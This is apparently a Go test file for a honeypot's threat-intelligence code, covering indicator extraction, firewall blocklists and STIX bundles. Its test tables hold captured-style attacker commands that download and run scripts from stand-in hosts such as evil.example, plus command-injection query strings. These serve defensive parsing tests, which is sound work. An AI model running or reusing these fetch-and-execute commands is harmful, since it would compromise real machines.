/*
©AngelaMos | 2026
ioc_test.go

Tests for the indicators in an event, and for the blocklists and STIX bundles

capturedEvent has a private source address, so the tests for URLs find no
indicator for the address.

Tests:
  Only a public source address is an indicator
  A URL ends where a shell or a web request ends it, and quotes change that
  Hosts that nobody else can reach and values that are too long are left out
  One event has at most 16 URLs
  The user agent or the SSH version names the tool behind an event
  The confidence of an address follows from the kind of event
  Every blocklist format has the addresses, and IPv6 gets ip6tables
  A STIX bundle has an identity and an indicator for each IOC with a pattern
  Captured text cannot break out of a STIX pattern

Connects to:
  ioc.go, blocklist.go, stix.go - the code under test
*/

package intel

import (
	"bytes"
	"encoding/json"
	"fmt"
	"strings"
	"testing"
	"time"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"

	"github.com/CarterPerez-dev/hive/pkg/types"
)

func capturedEvent(
	t *testing.T, service types.ServiceType, data map[string]any,
) *types.Event {
	t.Helper()

	serviceData, err := json.Marshal(data)
	require.NoError(t, err)
	return &types.Event{
		SourceIP:    "10.0.0.1",
		EventType:   types.EventCommand,
		ServiceType: service,
		Timestamp:   time.Now().UTC(),
		ServiceData: serviceData,
	}
}

func extracted(t *testing.T, ev *types.Event) []string {
	t.Helper()

	var found []string
	for _, ioc := range NewExtractor().Extract(ev) {
		assert.Equal(t, ev.Timestamp, ioc.LastSeen)
		found = append(found, ioc.Type.String()+" "+ioc.Value)
	}
	return found
}

func TestExtractPublicIP(t *testing.T) {
	ext := NewExtractor()
	ev := &types.Event{
		SourceIP:    "203.0.113.1",
		EventType:   types.EventConnect,
		ServiceType: types.ServiceSSH,
		Timestamp:   time.Now().UTC(),
	}

	iocs := ext.Extract(ev)
	require.Len(t, iocs, 1)
	assert.Equal(t, types.IOCIPv4, iocs[0].Type)
	assert.Equal(t, "203.0.113.1", iocs[0].Value)
}

func TestExtractSkipsPrivateAndLoopback(t *testing.T) {
	ext := NewExtractor()

	tests := []struct {
		name string
		ip   string
	}{
		{"private class A", "10.0.0.1"},
		{"private class C", "192.168.1.1"},
		{"loopback", "127.0.0.1"},
		{"private class B", "172.16.0.1"},
		{"link local", "169.254.10.1"},
		{"link local IPv6", "fe80::1"},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			ev := &types.Event{
				SourceIP:    tt.ip,
				EventType:   types.EventConnect,
				ServiceType: types.ServiceSSH,
				Timestamp:   time.Now().UTC(),
			}
			iocs := ext.Extract(ev)
			assert.Empty(t, iocs)
		})
	}
}

func TestURLsInShellCommands(t *testing.T) {
	tests := []struct {
		name    string
		command string
		want    []string
	}{
		{
			"plain download",
			"wget http://evil.example/payload",
			[]string{
				"url http://evil.example/payload", "domain evil.example",
			},
		},
		{
			"separator right after the address",
			"cd /tmp;wget http://203.0.113.5/bins.sh;chmod 777 bins.sh",
			[]string{"url http://203.0.113.5/bins.sh"},
		},
		{
			"both tools for one file",
			"(curl -s http://evil.example/x||wget -qO- " +
				"http://evil.example/x)|sh",
			[]string{"url http://evil.example/x", "domain evil.example"},
		},
		{
			"next command without a space",
			"wget http://evil.example/bot.sh&&sh bot.sh",
			[]string{
				"url http://evil.example/bot.sh", "domain evil.example",
			},
		},
		{
			"download in the background",
			"wget http://203.0.113.5/a&chmod 777 a&./a",
			[]string{"url http://203.0.113.5/a"},
		},
		{
			"query string without quotes",
			"curl http://evil.example/a?b=1&c=2",
			[]string{"url http://evil.example/a?b=1", "domain evil.example"},
		},
		{
			"quoted query string",
			`curl "http://evil.example/a?b=1&c=2" | sh`,
			[]string{
				"url http://evil.example/a?b=1&c=2", "domain evil.example",
			},
		},
		{
			"quoted script",
			`sh -c "wget http://evil.example/a&sh a"`,
			[]string{"url http://evil.example/a", "domain evil.example"},
		},
		{
			"quoted query string in a quoted script",
			`sh -c "curl 'http://evil.example/a?b=1&c=2'|sh"`,
			[]string{
				"url http://evil.example/a?b=1&c=2", "domain evil.example",
			},
		},
		{
			"shell variable in the path",
			"for a in arm x86; do wget http://evil.example/$a; done",
			[]string{"url http://evil.example/", "domain evil.example"},
		},
		{
			"two files on one host",
			"wget https://Evil.Example:8443/a http://u:p@evil.example/b",
			[]string{
				"url https://Evil.Example:8443/a", "domain evil.example",
				"url http://u:p@evil.example/b",
			},
		},
		{
			"addresses only the sensor can reach",
			"curl http://localhost/ http://127.0.0.1:8080/x " +
				"http://192.168.1.1/ http://[::1]/ http://$(id).x/",
			nil,
		},
		{
			"control characters",
			"wget http://evil.example/a\x00b",
			[]string{"url http://evil.example/a", "domain evil.example"},
		},
		{
			"longer than the store accepts",
			"wget http://evil.example/" + strings.Repeat("a", 4096),
			nil,
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			ev := capturedEvent(t, types.ServiceSSH, map[string]any{
				"command": tt.command,
			})
			assert.Equal(t, tt.want, extracted(t, ev))
		})
	}
}

func TestURLsInWebRequests(t *testing.T) {
	tests := []struct {
		name string
		data map[string]any
		want []string
	}{
		{
			"command injection in the query",
			map[string]any{
				"query": "cd+/tmp;wget+http://203.0.113.5/jaws+-O+/tmp/x",
			},
			[]string{"url http://203.0.113.5/jaws"},
		},
		{
			"encoded address in the query",
			map[string]any{"query": "u=http%3A%2F%2Fevil.example%2Fx.sh"},
			[]string{
				"url http://evil.example/x.sh", "domain evil.example",
			},
		},
		{
			"query string of an address",
			map[string]any{
				"query": "u=http%3A%2F%2Fevil.example%2Fa%3Fb%3D1%26c%3D2",
			},
			[]string{
				"url http://evil.example/a?b=1&c=2", "domain evil.example",
			},
		},
		{
			"next command after two ampersands",
			map[string]any{
				"query": "c=wget+http://evil.example/x%26%26sh+x",
			},
			[]string{"url http://evil.example/x", "domain evil.example"},
		},
		{
			"broken encoding",
			map[string]any{"query": "%zz&u=http://evil.example/x"},
			[]string{"url http://evil.example/x", "domain evil.example"},
		},
		{
			"form body",
			map[string]any{
				"headers": map[string]string{
					"Content-Type": "application/x-www-form-urlencoded",
				},
				"body": "cmd=curl+http%3A%2F%2Fevil.example%2Fx+-o+/tmp/x",
			},
			[]string{"url http://evil.example/x", "domain evil.example"},
		},
		{
			"JSON body",
			map[string]any{
				"headers": map[string]string{
					"Content-Type": "application/json",
				},
				"body": `{"url":"http://evil.example/a+b"}`,
			},
			[]string{"url http://evil.example/a+b", "domain evil.example"},
		},
		{
			"attack tool",
			map[string]any{"user_agent": "sqlmap/1.7.11#stable"},
			[]string{"user-agent sqlmap/1.7.11#stable"},
		},
		{
			"attack tool with an endless name",
			map[string]any{
				"user_agent": "sqlmap" + strings.Repeat("a", 4096),
			},
			nil,
		},
		{
			"browser",
			map[string]any{"user_agent": "Mozilla/5.0"},
			nil,
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			ev := capturedEvent(t, types.ServiceHTTP, tt.data)
			assert.Equal(t, tt.want, extracted(t, ev))
		})
	}
}

func TestQueriesOfOtherServicesAreNotDecoded(t *testing.T) {
	ev := capturedEvent(t, types.ServiceMySQL, map[string]any{
		"query": "SELECT 'http://evil.example/a+b'",
	})
	assert.Equal(t,
		[]string{"url http://evil.example/a+b", "domain evil.example"},
		extracted(t, ev),
	)
}

func TestIndicatorsPerEventAreLimited(t *testing.T) {
	var command strings.Builder
	for i := range 1000 {
		fmt.Fprintf(&command, "wget http://%d.evil.example/x;", i)
	}
	ev := capturedEvent(t, types.ServiceSSH, map[string]any{
		"command": command.String(),
	})
	assert.Len(t, extracted(t, ev), 2*maxURLs)
}

func TestToolFamily(t *testing.T) {
	tests := []struct {
		name string
		data map[string]any
		want string
	}{
		{
			"SSH client",
			map[string]any{"client_version": "SSH-2.0-paramiko_3.4.0"},
			"paramiko",
		},
		{
			"web scanner",
			map[string]any{"user_agent": "sqlmap/1.7.11#stable"},
			"sqlmap",
		},
		{"browser", map[string]any{"user_agent": "Mozilla/5.0"}, ""},
		{"no client", map[string]any{"command": "id"}, ""},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			ev := capturedEvent(t, types.ServiceSSH, tt.data)
			assert.Equal(t, tt.want, NewExtractor().ToolFamily(ev))
		})
	}

	assert.Empty(t, NewExtractor().ToolFamily(&types.Event{}))
}

func TestConfidenceByEventType(t *testing.T) {
	ext := NewExtractor()

	tests := []struct {
		name      string
		eventType types.EventType
		want      int
	}{
		{"exploit", types.EventExploit, 95},
		{"command", types.EventCommand, 85},
		{"login success", types.EventLoginSuccess, 80},
		{"login failed", types.EventLoginFailed, 80},
		{"scan", types.EventScan, 70},
		{"connect", types.EventConnect, 50},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			ev := &types.Event{
				SourceIP:    "203.0.113.1",
				EventType:   tt.eventType,
				ServiceType: types.ServiceSSH,
				Timestamp:   time.Now().UTC(),
			}
			iocs := ext.Extract(ev)
			require.NotEmpty(t, iocs)
			assert.Equal(t, tt.want, iocs[0].Confidence)
		})
	}
}

func TestFilterIPs(t *testing.T) {
	iocs := []*types.IOC{
		{Type: types.IOCIPv4, Value: "1.2.3.4"},
		{Type: types.IOCURL, Value: "http://evil.com"},
		{Type: types.IOCIPv6, Value: "2001:db8::1"},
		{Type: types.IOCDomain, Value: "evil.com"},
	}

	filtered := FilterIPs(iocs)
	assert.Len(t, filtered, 2)
}

func TestFilterByMinConfidence(t *testing.T) {
	iocs := []*types.IOC{
		{
			Type: types.IOCIPv4, Value: "1.2.3.4",
			Confidence: 90,
		},
		{
			Type: types.IOCIPv4, Value: "5.6.7.8",
			Confidence: 50,
		},
		{
			Type: types.IOCIPv4, Value: "9.10.11.12",
			Confidence: 80,
		},
	}

	filtered := FilterByMinConfidence(iocs, 80)
	assert.Len(t, filtered, 2)
}

func TestGenerateBlocklistFormats(t *testing.T) {
	now := time.Now().UTC()
	iocs := []*types.IOC{
		{
			Type: types.IOCIPv4, Value: "1.2.3.4",
			FirstSeen: now, LastSeen: now,
			SightCount: 1, Confidence: 90,
			Source: "honeypot:ssh",
			Tags:   []string{"service:ssh"},
		},
		{
			Type: types.IOCIPv4, Value: "5.6.7.8",
			FirstSeen: now, LastSeen: now,
			SightCount: 2, Confidence: 85,
			Source: "honeypot:http",
			Tags:   []string{"service:http"},
		},
	}

	tests := []struct {
		name     string
		format   string
		contains string
	}{
		{"plain", FormatPlain, "1.2.3.4\n"},
		{
			"iptables", FormatIPTables,
			"iptables -A INPUT -s 1.2.3.4 -j DROP",
		},
		{"nginx", FormatNginx, "deny 1.2.3.4;"},
		{"csv header", FormatCSV, "ip,type,first_seen"},
		{"csv row", FormatCSV, "1.2.3.4,ipv4"},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			result := GenerateBlocklist(iocs, tt.format)
			assert.Contains(t, result, tt.contains)
		})
	}
}

func TestIPTablesRulesMatchTheAddressFamily(t *testing.T) {
	rules := GenerateBlocklist([]*types.IOC{
		{Type: types.IOCIPv4, Value: "203.0.113.7"},
		{Type: types.IOCIPv6, Value: "2001:db8::bad"},
	}, FormatIPTables)

	_, commands, found := strings.Cut(rules, "\n\n")
	require.True(t, found)
	assert.Equal(t,
		"iptables -A INPUT -s 203.0.113.7 -j DROP\n"+
			"ip6tables -A INPUT -s 2001:db8::bad -j DROP\n",
		commands,
	)
}

func TestSTIXBundleStructure(t *testing.T) {
	now := time.Now().UTC()
	iocs := []*types.IOC{
		{
			Type: types.IOCIPv4, Value: "1.2.3.4",
			FirstSeen: now, LastSeen: now,
			SightCount: 1, Confidence: 90,
			Source: "honeypot:ssh",
			Tags:   []string{"service:ssh"},
		},
	}

	iocs = append(iocs,
		&types.IOC{Type: types.IOCSSHKey, Value: "has no pattern"},
		&types.IOC{Type: types.IOCDomain, Value: "evil.example"},
	)

	var data bytes.Buffer
	require.NoError(t, WriteSTIXBundle(&data, iocs))

	var bundle map[string]interface{}
	require.NoError(t, json.Unmarshal(data.Bytes(), &bundle))

	assert.Equal(t, "bundle", bundle["type"])
	assert.Regexp(t, `^bundle--[0-9a-f-]{36}$`, bundle["id"])

	objects, ok := bundle["objects"].([]interface{})
	require.True(t, ok)
	require.Len(t, objects, 3)

	identity, ok := objects[0].(map[string]interface{})
	require.True(t, ok)
	assert.Equal(t, "identity", identity["type"])
	assert.Equal(t,
		"Hive Honeypot Network", identity["name"],
	)
	assert.Equal(t, "2.1", identity["spec_version"])

	indicator, ok := objects[1].(map[string]interface{})
	require.True(t, ok)
	assert.Equal(t, "indicator", indicator["type"])
	assert.Equal(t, "stix", indicator["pattern_type"])
	assert.Contains(t, indicator["pattern"], "1.2.3.4")
}

func TestSTIXPatternsQuoteCapturedText(t *testing.T) {
	pattern := iocToSTIXPattern(&types.IOC{
		Type:  types.IOCUserAgent,
		Value: `sqlmap' OR url:value = 'x\`,
	})
	assert.Equal(t,
		`[network-traffic:extensions.'http-request-ext'.`+
			`request_header.'User-Agent' = `+
			`'sqlmap\' OR url:value = \'x\\']`,
		pattern,
	)
}

func TestHasTag(t *testing.T) {
	ioc := &types.IOC{
		Tags: []string{"service:ssh", "exploit-attempt"},
	}

	assert.True(t, HasTag(ioc, "service:ssh"))
	assert.True(t, HasTag(ioc, "SERVICE:SSH"))
	assert.True(t, HasTag(ioc, "exploit-attempt"))
	assert.False(t, HasTag(ioc, "nonexistent"))
}
